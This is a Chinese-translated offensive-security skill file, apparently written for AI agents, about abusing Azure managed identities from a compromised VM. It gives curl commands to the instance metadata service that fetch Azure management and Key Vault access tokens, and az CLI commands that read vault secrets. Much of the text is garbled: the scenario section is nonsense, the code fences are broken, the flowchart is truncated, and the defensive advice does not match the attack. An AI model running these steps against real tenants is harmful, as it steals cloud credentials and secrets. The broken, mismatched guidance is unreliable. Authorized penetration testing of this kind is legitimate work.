---
name: azure-managed-identity-abuse
title: Azure 托管标识滥用
description: 从已攻陷的 Azure 虚拟机（VM）、Functions 或 App Services 滥用 Azure 托管标识，无缝请求有效的、高权限的 Azure AD 访问令牌，并在无需显式凭据的情况下在云环境中横向移动。
platforms: [all]
severity_hint: 按实际影响评估（原难度：intermediate）
tags: [cloud-security, azure, managed-identity, imds, penetration-testing, lateral-movement]
source: https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/penetration-testing/cloud-security/azure-managed-identity-abuse/SKILL.md
license: Apache-2.0
author: CyberSkills-Elite
---

# Azure 托管标识滥用

## 使用场景
- 何时 到 何时 工作流程

### 阶段 1：验证环境

```bash
# 概念：1. curl -H Metadata:true "http://169.254.169.254/metadata/instance?api-version=2021-02-01"

# 2. ```

### 阶段 2：请求 Azure AD 令牌

```bash
# 概念：curl 'http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https%3A%2F%2Fmanagement.azure.com%2F' -H Metadata:true > token.json

# curl 'http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https%3A%2F%2Fvault.azure.net' -H Metadata:true > vault_token.json

# ```

### 阶段 3：滥用关联权限

```bash
# 1. curl -H "Authorization: Bearer <TOKEN>" https://management.azure.com/subscriptions?api-version=2020-01-01

# 2. CONNECT az CLI az login --identity
az keyvault secret show --name MySecret --vault-name TargetVault
```

#### 决策点 🔀
```mermaid
flowchart TD
    A[攻陷 ] --> B[测试 ]
    B --> C{是否 }
    C -->|是| D[请求 ]
    C -->|否| E[检查 D --> F[转向 ]
```


## 前置条件
- 目标环境的授权范围与交战规则
- 攻击/分析平台上已安装适当的工具
- 理解目标技术栈与架构
- 准备好用于记录发现与固定证据的文档模板


## 输出格式
```
Azure 托管标识滥用 —— 评估报告
============================================================
目标：[目标标识]
评估人员：[操作员姓名]
日期：[评估日期]
范围：[授权范围]
MITRE ATT&CK：[相关技术 ID]

发现摘要：
  [发现 1]：[严重程度] — [简要描述]
  [发现 2]：[严重程度] — [简要描述]

详细结果：
  阶段 1：[阶段名称]
    - 结果：[结果]
    - 证据：[截图/日志引用]
    - 影响：[业务影响评估]

  阶段 2：[阶段名称]
    - 结果：[结果]
    - 证据：[截图/日志引用]
    - 影响：[业务影响评估]

风险评级：[严重/高/中/低/信息]
建议：
  1. [立即修复步骤]
  2. [长期加固措施]
  3. [监控/检测改进]
```

## 🔵 蓝队
- 部署健壮的 WAF 规则以检测异常。
- 监控日志中的异常访问模式。


## 📚 共享资源
> 关于适用于所有漏洞类别的跨领域方法论，请参阅：
> - [`_shared/references/elite-chaining-strategy.md`](../_shared/references/elite-chaining-strategy.md) — 漏洞利用链方法论与高赏金链式组合模式
> - [`_shared/references/elite-report-writing.md`](../_shared/references/elite-report-writing.md) — 面向 HackerOne 优化的报告写作、CWE 快速参考
> - [`_shared/references/real-world-bounties.md`](../_shared/references/real-world-bounties.md) — 按漏洞类别整理的已披露真实赏金案例

## 参考资料
- Microsoft：[Managed identities for Azure resources](https://learn.microsoft.com/en-us/azure/active-directory/managed-identities-azure-resources/overview)
- HackTricks：[Azure Managed Identity Abuse](https://book.hacktricks.xyz/cloud-security/azure-security/az-managed-identities)

---

> 来源：[awesome-offensive-security-skills](https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/penetration-testing/cloud-security/azure-managed-identity-abuse/SKILL.md)
> 作者：CyberSkills-Elite；许可证：Apache-2.0
> 本文件为中文逐句翻译；代码块、命令、Payload、URL 与专有名词保持原文，结构未做删改。
